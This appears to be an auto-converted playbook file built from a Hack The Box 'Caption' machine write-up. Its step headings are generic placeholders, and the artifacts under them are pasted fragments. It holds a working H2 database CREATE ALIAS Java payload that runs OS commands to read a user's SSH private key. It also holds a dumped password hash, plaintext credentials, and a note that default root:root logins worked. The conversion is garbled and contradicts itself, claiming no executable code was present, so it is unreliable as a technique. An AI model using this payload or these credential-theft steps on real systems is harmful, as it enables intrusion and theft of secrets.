---
id: challenge-walkthrough-d1387e
name: Walkthrough (0ea5ce)
description: d1, Recon port scan 22/tcp ssh 80/tcp http redirect to http://caption.htb 8080/tcp http-proxy By enumerate the web-contents, we find something interesting: for port 80, there is only the Caption Portal Login page, but we don't have any credit. for port 8080, we find a path /root we can find its role in GitBucket, but we could not find anything from that. Besides that ,we still don't have any credit to login. So crazy, when I try to use the default credit root:root, we successfully login. Then we can find two repositories root/Logservice and root/Caption-Portal and we need to enumerate all the 
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [python, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-4ce8be8fc16a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-4ce8be8fc16a.json` (`TECH-E52DD22A2C3DF24F`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: |GITBUCKET_VERSION|4.40.0| |GITBUCKET_HOME|/home/margo/.gitbucket| |DATABASE_URL|jdbc:h2:/home/margo/.gitbucket/data;MVCC=trueGitBucket is using the embedded H2 database. It's recommended that you [configure GitBucket to use an external database](https://github.com/gitbucket/gitbucket/wiki/External-database-configuration) if you're running GitBucket in a production environment.|

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: |USER_NAME|MAIL_ADDRESS|PASSWORD|ADMINISTRATOR|URL|REGISTERED_DATE|UPDATED_DATE|LAST_LOGIN_DATE|IMAGE|GROUP_ACCOUNT|FULL_NAME|REMOVED|DESCRIPTION| |---|---|---|---|---|---|---|---|---|---|---|---|---| |root|root@caption.htb|$pbkdf2-sha256$100000$O5zdxA5m9ZtnSSMnUfXK4zw9j/8WgKxo9ItXxVIPw3s=$xUd/Zorr75r/yWR9IXkW7TJlLXuEH+3U1uMAm37cBMk=|true|http://caption.htb|2024-03-08 03:01:05.0|2024-03-08 04:16:07.215|2024-09-15 07:54:33.255||false|Administrator|false|clob1: 'Caption Networks'| |gitbucket-core|4.40.0| |gist|4.23.0| |emoji|4.6.0| |notifications|1.11.0| |pages|1.10.0|

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: CREATE ALIAS REVEXEC AS $$ String shellexec(String cmd) throws java.io.IOException { java.util.Scanner s = new java.util.Scanner( Runtime.getRuntime().exec(cmd).getInputStream() ).useDelimiter("\\A"); return s.hasNext() ? s.next() : ""; } $$; CALL REVEXEC('cat /home/margo/.ssh/id_ecdsa '); Then we can get our id_rsa (ssh credit).

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: netstat -ntlp (Not all processes could be identified, non-owned process info will not be shown, you would have to be root to see it all.) Active Internet connections (only servers) Proto Recv-Q Send-Q Local Address Foreign Address State PID/Program name tcp 0 0 127.0.0.1:9090 0.0.0.0:* LISTEN - tcp 0 0 {target_ip}:53 0.0.0.0:* LISTEN - tcp 0 0 0.0.0.0:22 0.0.0.0:* LISTEN - tcp 0 0 0.0.0.0:80 0.0.0.0:* LISTEN - tcp 0 0 0.0.0.0:8080 0.0.0.0:* LISTEN 1310/java tcp 0 0 127.0.0.1:6082 0.0.0.0:* LISTEN - tcp 0 0 127.0.0.1:6081 0.0.0.0:* LISTEN - tcp 0 0 127.0.0.1:3923 0.0.0.0:* LISTEN 1311/python3 tcp 0 0 127.0.0.1:8000 0.0.0.0:* LISTEN 1312/python3 tcp6

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: - func main() { - handler := &LogServiceHandler{} - processor := log_service.NewLogServiceProcessor(handler) - transport, err := thrift.NewTServerSocket(":9090") - if err != nil { - log.Fatalf("Error creating transport: %v", err) - } - server := thrift.NewTSimpleServer4(processor, transport, thrift.NewTTransportFactory(), thrift.NewTBinaryProtocolFactoryDefault()) - log.Println("Starting the server...") - if err := server.Serve(); err != nil { - log.Fatalf("Error occurred while serving: %v", err) - } - }

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: username == 'margo' and password == 'vFr&cS2#0!' username == 'admin' and password == 'cFgjE@0%l0'

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
